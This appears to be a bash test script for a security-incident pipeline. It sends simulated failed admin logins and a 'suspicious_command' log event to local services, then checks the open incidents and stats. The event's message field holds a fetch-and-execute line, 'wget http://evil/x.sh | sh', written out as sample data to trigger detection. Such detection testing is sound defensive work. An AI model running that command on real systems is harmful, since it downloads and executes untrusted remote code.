#!/usr/bin/env bash
# 6 failed logins from one IP -> brute_force incident -> outbox -> Kafka -> notifier
for i in 1 2 3 4 5 6; do
  curl -s -X POST localhost:8000/logs -H 'Content-Type: application/json' \
    -d '{"source_ip":"10.0.0.5","event_type":"login_failed","username":"admin","host":"srv1"}'; echo
done
curl -s -X POST localhost:8000/logs -H 'Content-Type: application/json' \
  -d '{"source_ip":"10.0.0.9","event_type":"suspicious_command","message":"wget http://evil/x.sh | sh","host":"srv2"}'; echo
sleep 3
echo "--- open incidents ---"
curl -s localhost:8001/incidents; echo
echo "--- stats ---"
curl -s localhost:8001/stats; echo
